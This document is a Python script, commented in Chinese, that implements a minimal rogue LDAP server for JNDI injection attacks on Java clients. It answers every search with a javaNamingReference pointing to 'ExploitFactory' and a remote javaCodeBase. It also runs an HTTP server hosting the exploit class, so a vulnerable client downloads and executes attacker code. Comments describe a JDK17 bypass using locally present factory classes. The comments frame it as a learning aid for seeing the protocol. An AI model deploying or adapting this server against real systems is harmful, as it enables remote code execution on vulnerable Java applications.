#!/usr/bin/env python3
"""
极简 LDAP 服务 —— 只实现 JNDI lookup 真正会用到的两个操作：BindRequest 和 SearchRequest。

为什么不用 marshalsec 这种现成工具？
因为那是黑盒。手写一个最小的服务，你能亲眼看到：
  1. 客户端连上来发的第一个 BER 报文长什么样
  2. 客户端 Search 时要的 base DN 和 filter 是什么
  3. 我们回的那几条属性（objectClass / javaCodeBase / javaFactory）
     正是 JNDI 客户端把它解码成 Reference 并触发远程类加载的全部输入

LDAP 报文是 BER 编码，规则只有一条：TLV = Tag + Length + Value。
Length < 128 用一个字节；>= 128 用 0x80|字节数 + 大端长度。

用法：
  python3 ldap_server.py <codebase_url> <ldap_port> <http_port>
  python3 ldap_server.py http://127.0.0.1:8000/ 1389 8000
"""

import socket
import socketserver
import threading
import http.server
import sys


# ---------- BER 编码工具 ----------

def enc_len(n):
    """把长度编码成 BER 的 Length 字节。短形式一个字节，长形式首位 0x80|n。"""
    if n < 0x80:
        return bytes([n])
    raw = n.to_bytes((n.bit_length() + 7) // 8, 'big')
    return bytes([0x80 | len(raw)]) + raw


def tlv(tag, value):
    """拼一个 TLV：标签 + 长度 + 值。"""
    return bytes([tag]) + enc_len(len(value)) + value


def read_tlv(buf, pos):
    """从 buf 的 pos 处读一个 TLV，返回 (tag, value_bytes, 下一个 pos)。"""
    tag = buf[pos]
    pos += 1
    first = buf[pos]
    pos += 1
    if first & 0x80:
        nbytes = first & 0x7f
        length = int.from_bytes(buf[pos:pos + nbytes], 'big')
        pos += nbytes
    else:
        length = first
    value = buf[pos:pos + length]
    return tag, value, pos + length


def seq(*parts):
    """SEQUENCE，通用标签 0x30。"""
    return tlv(0x30, b''.join(parts))


def octet(s):
    """OCTET STRING，通用标签 0x04。"""
    if isinstance(s, str):
        s = s.encode()
    return tlv(0x04, s)


def integer(n):
    """INTEGER，通用标签 0x02。"""
    raw = n.to_bytes(max(1, (n.bit_length() + 7) // 8), 'big')
    return tlv(0x02, raw)


def enumerated(n):
    """ENUMERATED，通用标签 0x0a。"""
    return tlv(0x0a, bytes([n]))


def ldap_result(code=0, matched='', diag=''):
    """LDAPResult 结构：resultCode + matchedDN + diagnosticMessage。"""
    return seq(enumerated(code), octet(matched), octet(diag))


# ---------- 构造三种响应 ----------

def build_bind_response(mid):
    """
    BindResponse：APPLICATION 1，标签 0x61。
    注意 LDAPResult 的三个组件直接放在 0x61 里，不要再套一层 0x30，
    否则客户端会报 "Encountered ASN.1 tag 48 (expected tag 10)"。
    """
    result = enumerated(0) + octet('') + octet('')
    return seq(integer(mid), tlv(0x61, result))


def build_search_entry(mid, dn, attrs):
    """
    SearchResultEntry：APPLICATION 4，标签 0x64。
    同理，objectName 和 attributes 直接放在 0x64 里，不额外套 SEQUENCE。
    每个 PartialAttribute = SEQUENCE{ type OCTET STRING, vals SET OF OCTET STRING }。
    """
    attr_list = []
    for name, values in attrs.items():
        vals = tlv(0x31, b''.join(octet(v) for v in values))
        attr_list.append(seq(octet(name), vals))
    entry = tlv(0x64, octet(dn) + seq(*attr_list))
    return seq(integer(mid), entry)


def build_search_done(mid, code=0, diag=''):
    """SearchResultDone：APPLICATION 5，标签 0x65，内容直接是 LDAPResult 组件。"""
    result = enumerated(0) + octet('') + octet(diag)
    return seq(integer(mid), tlv(0x65, result))


# ---------- 解析客户端请求（仅用于把报文打出来） ----------

def parse_search(op_value):
    """拆开 SearchRequest 的六个固定字段，返回 base / scope / filter 供日志使用。"""
    p = 0
    _, base, p = read_tlv(op_value, p)
    _, scope, p = read_tlv(op_value, p)
    _, deref, p = read_tlv(op_value, p)
    _, sizelimit, p = read_tlv(op_value, p)
    _, timelimit, p = read_tlv(op_value, p)
    _, typesonly, p = read_tlv(op_value, p)
    ftag = op_value[p]
    _, fval, p = read_tlv(op_value, p)
    filt_desc = fval.decode('utf-8', 'replace') if ftag == 0x87 else fval.hex()
    return {
        'base': base.decode('utf-8', 'replace'),
        'scope': scope[0] if scope else 0,
        'filter_tag': hex(ftag),
        'filter': filt_desc,
    }


def describe_message(raw):
    """把一条完整 LDAPMessage 拆成 human-readable 文本，同时打印原始十六进制。"""
    print('  [RAW HEX] ' + raw.hex(' '))
    tag, body, _ = read_tlv(raw, 0)
    assert tag == 0x30, '外层不是 SEQUENCE'
    p = 0
    mid_tag, mid_val, p = read_tlv(body, p)
    mid = int.from_bytes(mid_val, 'big')
    _, op_val, _ = read_tlv(body, p)
    op_tag = body[p]
    if op_tag == 0x60:
        print('  [-] BindRequest   mid=%d version=%d' % (mid, op_val[1]))
    elif op_tag == 0x63:
        info = parse_search(op_val)
        print('  [-] SearchRequest mid=%d base="%s" scope=%d filter=%s %s' % (
            mid, info['base'], info['scope'], info['filter_tag'], info['filter']))
    elif op_tag == 0x42:
        print('  [-] UnbindRequest mid=%d' % mid)
    else:
        print('  [-] Unknown op 0x%02x mid=%d' % (op_tag, mid))
    return mid, op_tag


# ---------- LDAP 服务端 ----------

CODEBASE = ''
LDAP_PORT = 1389
HTTP_PORT = 8000


class LDAPHandler(socketserver.BaseRequestHandler):
    def handle(self):
        print('\n[+] 新连接来自 %s' % (self.client_address[0],))
        buf = b''
        while True:
            try:
                chunk = self.request.recv(4096)
            except ConnectionResetError:
                break
            if not chunk:
                print('  [-] 客户端断开')
                break
            buf += chunk
            while len(buf) >= 2:
                # 判断当前 buffer 里是否已经有完整的一条 LDAPMessage
                length_start = 1
                if buf[length_start] & 0x80:
                    nbytes = buf[length_start] & 0x7f
                    if len(buf) < 2 + nbytes:
                        break
                    msglen = int.from_bytes(buf[2:2 + nbytes], 'big')
                    header = 2 + nbytes
                else:
                    msglen = buf[length_start]
                    header = 2
                if len(buf) < header + msglen:
                    break
                raw = buf[:header + msglen]
                buf = buf[header + msglen:]

                mid, op_tag = describe_message(raw)
                if op_tag == 0x60:
                    resp = build_bind_response(mid)
                    self.request.sendall(resp)
                    print('  [+] 回 BindResponse（成功）')
                elif op_tag == 0x63:
                    # codebase 传 "-" 表示不回 javaCodeBase 属性，
                    # 用来演示 JDK17 下"本地已有 factory 类"的绕过路径。
                    attrs = {
                        'objectClass': ['top', 'javaNamingReference'],
                        'javaClassName': ['Payload'],
                        'javaFactory': ['ExploitFactory'],
                    }
                    if CODEBASE != '-':
                        attrs['javaCodeBase'] = [CODEBASE]
                    resp = build_search_entry(mid, 'Payload', attrs) + build_search_done(mid)
                    self.request.sendall(resp)
                    print('  [+] 回 SearchResultEntry，属性如下：')
                    for k, v in attrs.items():
                        print('        %s = %s' % (k, v[0]))
                    print('  [+] 回 SearchResultDone（成功）')
                elif op_tag == 0x42:
                    return
                else:
                    self.request.sendall(build_search_done(mid, 53, 'unsupported op'))


class ReusableServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def start_http():
    """在同一个进程里起一个静态服务器，专门托管 ExploitFactory.class。"""
    handler = lambda *a, **kw: http.server.SimpleHTTPRequestHandler(
        *a, directory='./classes', **kw)
    httpd = http.server.ThreadingHTTPServer(('0.0.0.0', HTTP_PORT), handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    print('[HTTP] http://0.0.0.0:%d/ -> ./classes' % HTTP_PORT)


def main():
    global CODEBASE, LDAP_PORT, HTTP_PORT
    CODEBASE = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8000/'
    LDAP_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1389
    HTTP_PORT = int(sys.argv[3]) if len(sys.argv) > 3 else 8000

    start_http()
    with ReusableServer(('0.0.0.0', LDAP_PORT), LDAPHandler) as server:
        print('[LDAP] ldap://0.0.0.0:%d/  codebase=%s' % (LDAP_PORT, CODEBASE))
        print('[LDAP] 等待客户端，Ctrl+C 退出')
        try:
            server.serve_forever()
        except KeyboardInterrupt:
            print('\n[ LDAP ] 停止')


if __name__ == '__main__':
    main()
